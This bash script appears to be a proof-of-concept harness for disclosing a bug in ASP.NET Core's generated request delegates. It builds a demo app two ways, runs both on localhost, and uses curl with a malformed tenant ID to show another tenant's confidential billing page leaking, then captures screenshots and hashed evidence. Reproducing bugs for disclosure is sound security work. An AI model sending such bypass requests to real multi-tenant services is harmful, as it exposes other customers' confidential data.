#!/usr/bin/env bash
set -euo pipefail

ROOT=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)
cd "$ROOT"

PROJECT=RdgFilterStatusGuard.csproj
OUTPUT="$ROOT/evidence"
TOOLS="$ROOT/.poc-tools"
GENERATED_URL=http://127.0.0.1:5199
RUNTIME_URL=http://127.0.0.1:5200
ATTACKER_TENANT=11111111-1111-1111-1111-111111111111
PLATFORM_TENANT=00000000-0000-0000-0000-000000000000

for command in dotnet curl node npm grep sha256sum; do
  command -v "$command" >/dev/null || {
    echo "Missing required command: $command" >&2
    exit 1
  }
done

sdk=$(dotnet --version)
[[ "$sdk" == "11.0.101" ]] || {
  echo "Expected .NET SDK 11.0.101; found $sdk" >&2
  exit 1
}

dotnet --list-runtimes | grep -q '^Microsoft.AspNetCore.App 11\.0\.1 ' || {
  echo "Microsoft.AspNetCore.App runtime 11.0.1 is required." >&2
  exit 1
}

rm -rf "$OUTPUT" "$TOOLS" "$ROOT/bin" "$ROOT/obj"
mkdir -p "$OUTPUT" "$TOOLS"
dotnet --info > "$OUTPUT/dotnet-info.txt"

dotnet restore "$PROJECT"
dotnet build "$PROJECT" -c Release --no-restore -p:RdgEnabled=true \
  -p:BaseIntermediateOutputPath=obj/generated/ -o bin/generated --nologo
dotnet build "$PROJECT" -c Release --no-restore -p:RdgEnabled=false \
  -p:BaseIntermediateOutputPath=obj/runtime/ -o bin/runtime --nologo

npm --prefix "$TOOLS" init -y >/dev/null
npm --prefix "$TOOLS" install --no-audit --no-fund playwright >/dev/null
"$TOOLS/node_modules/.bin/playwright" install --with-deps chromium
cp capture.mjs "$TOOLS/capture.mjs"

server_pid=''
stop_server() {
  if [[ -n "${server_pid:-}" ]]; then
    kill "$server_pid" 2>/dev/null || true
    wait "$server_pid" 2>/dev/null || true
    server_pid=''
  fi
}
trap stop_server EXIT INT TERM

start_server() {
  local dll=$1
  local url=$2
  local log=$3

  ASPNETCORE_URLS="$url" \
    dotnet exec --fx-version 11.0.1 "$dll" > "$log" 2>&1 &
  server_pid=$!

  for _ in $(seq 1 60); do
    if curl -fsS "$url/health" >/dev/null; then
      return 0
    fi
    sleep 1
  done

  cat "$log" >&2
  return 1
}

# Generated build: boundary controls plus final browser replay.
start_server "$ROOT/bin/generated/RdgFilterStatusGuard.dll" \
  "$GENERATED_URL" "$OUTPUT/generated-server.log"

curl -sS -D "$OUTPUT/preauth-headers.txt" -o /dev/null \
  "$GENERATED_URL/accounts/not-a-guid/billing"
grep -Eq '^HTTP/.* 302' "$OUTPUT/preauth-headers.txt"

curl -sS -L -c "$OUTPUT/generated-cookie.jar" -b "$OUTPUT/generated-cookie.jar" \
  "$GENERATED_URL/login?returnUrl=%2Fworkspace" \
  -o "$OUTPUT/generated-workspace.html"

direct_code=$(curl -sS -b "$OUTPUT/generated-cookie.jar" \
  -D "$OUTPUT/generated-direct-platform-headers.txt" \
  -o "$OUTPUT/generated-direct-platform.html" \
  -w '%{http_code}' \
  "$GENERATED_URL/accounts/$PLATFORM_TENANT/billing")
[[ "$direct_code" == "403" ]]
grep -F 'This account is not available' "$OUTPUT/generated-direct-platform.html" >/dev/null
! grep -F 'Quarterly margin adjustment' "$OUTPUT/generated-direct-platform.html" >/dev/null

malformed_code=$(curl -sS -b "$OUTPUT/generated-cookie.jar" \
  -D "$OUTPUT/generated-malformed-headers.txt" \
  -o "$OUTPUT/generated-malformed.html" \
  -w '%{http_code}' \
  "$GENERATED_URL/accounts/not-a-guid/billing")
[[ "$malformed_code" == "403" ]]
grep -F 'Platform Operations' "$OUTPUT/generated-malformed.html" >/dev/null
grep -F 'Quarterly margin adjustment — confidential' \
  "$OUTPUT/generated-malformed.html" >/dev/null

(
  cd "$TOOLS"
  OUTPUT_DIR="$OUTPUT" BASE_URL="$GENERATED_URL" node capture.mjs
)

stop_server

grep -F 'TENANT_DENY mode=generated' "$OUTPUT/generated-server.log" >/dev/null
grep -F 'BINDING_FAILURE_REMAP mode=generated' "$OUTPUT/generated-server.log" >/dev/null
grep -F 'BILLING_READ mode=generated' "$OUTPUT/generated-server.log" >/dev/null
grep -F 'BILLING_WRITE mode=generated' "$OUTPUT/generated-server.log" >/dev/null

# Matched runtime RequestDelegateFactory control using the same source and request.
start_server "$ROOT/bin/runtime/RdgFilterStatusGuard.dll" \
  "$RUNTIME_URL" "$OUTPUT/runtime-server.log"

curl -sS -L -c "$OUTPUT/runtime-cookie.jar" -b "$OUTPUT/runtime-cookie.jar" \
  "$RUNTIME_URL/login?returnUrl=%2Fworkspace" \
  -o "$OUTPUT/runtime-workspace.html"

valid_code=$(curl -sS -b "$OUTPUT/runtime-cookie.jar" \
  -o "$OUTPUT/runtime-valid-own.html" -w '%{http_code}' \
  "$RUNTIME_URL/accounts/$ATTACKER_TENANT/billing")
[[ "$valid_code" == "200" ]]
grep -F 'External Services' "$OUTPUT/runtime-valid-own.html" >/dev/null

runtime_code=$(curl -sS -b "$OUTPUT/runtime-cookie.jar" \
  -D "$OUTPUT/runtime-malformed-headers.txt" \
  -o "$OUTPUT/runtime-malformed.html" \
  -w '%{http_code}' \
  "$RUNTIME_URL/accounts/not-a-guid/billing")
[[ "$runtime_code" == "403" ]]
! grep -F 'Platform Operations' "$OUTPUT/runtime-malformed.html" >/dev/null
! grep -F 'Quarterly margin adjustment' "$OUTPUT/runtime-malformed.html" >/dev/null

stop_server

grep -F 'BINDING_FAILURE_REMAP mode=runtime' "$OUTPUT/runtime-server.log" >/dev/null
if grep -F 'BILLING_READ mode=runtime' "$OUTPUT/runtime-server.log" \
    | grep -F "tenant=$PLATFORM_TENANT" >/dev/null; then
  echo "Runtime control unexpectedly invoked the handler with Guid.Empty." >&2
  exit 1
fi

{
  echo "EVIDENCE_STATUS=FINAL_REPLAY_PASS"
  echo "TARGET_SDK=11.0.101"
  echo "TARGET_RUNTIME=Microsoft.AspNetCore.App 11.0.1"
  echo "SOURCE_TAG=v11.0.1"
  echo "SOURCE_COMMIT=eaa350d1b3433cb72cdc1c80529274914e73374e"
  echo "WORKFLOW_COMMIT=${GITHUB_SHA:-local}"
  echo
  echo "=== GENERATED SECURITY EVENTS ==="
  grep -E 'TENANT_DENY|BINDING_FAILURE_REMAP|BILLING_READ|BILLING_WRITE' \
    "$OUTPUT/generated-server.log"
  echo
  echo "=== RUNTIME CONTROL EVENTS ==="
  grep -E 'TENANT_DENY|BINDING_FAILURE_REMAP|BILLING_READ|BILLING_WRITE' \
    "$OUTPUT/runtime-server.log" || true
  echo
  echo "=== HTTP CONTROLS ==="
  echo "preauth=302"
  echo "generated_direct_valid_platform=$direct_code"
  echo "generated_malformed=$malformed_code"
  echo "runtime_valid_own=$valid_code"
  echo "runtime_malformed=$runtime_code"
  echo
  echo "=== SCREENSHOT CAPTURE ==="
  echo "browser=Playwright Chromium"
  echo "viewport=1440x900"
  echo "context=fresh single uninterrupted browser context"
  echo "capture_api=page.screenshot(fullPage=true)"
  echo "image_processing=none"
  echo "overlays=none"
  echo "annotations=none"
  echo "cropping=none"
  echo "compositing=none"
  echo "helper_labels=none"
} > "$OUTPUT/runtime-evidence.txt"

cp "$PROJECT" Program.cs run-poc.sh capture.mjs global.json "$OUTPUT/"
(
  cd "$OUTPUT"
  sha256sum \
    "$PROJECT" Program.cs run-poc.sh capture.mjs global.json \
    01-start.png 02-exploit.png 03-result.png \
    dotnet-info.txt generated-server.log runtime-server.log \
    generated-direct-platform.html generated-malformed.html \
    runtime-valid-own.html runtime-malformed.html runtime-evidence.txt \
    | sort > SHA256SUMS
)

printf '\nReproduction passed.\n'
printf 'Raw attacker-view screenshots:\n'
printf '  %s\n' "$OUTPUT/01-start.png" "$OUTPUT/02-exploit.png" "$OUTPUT/03-result.png"
printf 'Runtime evidence: %s\n' "$OUTPUT/runtime-evidence.txt"
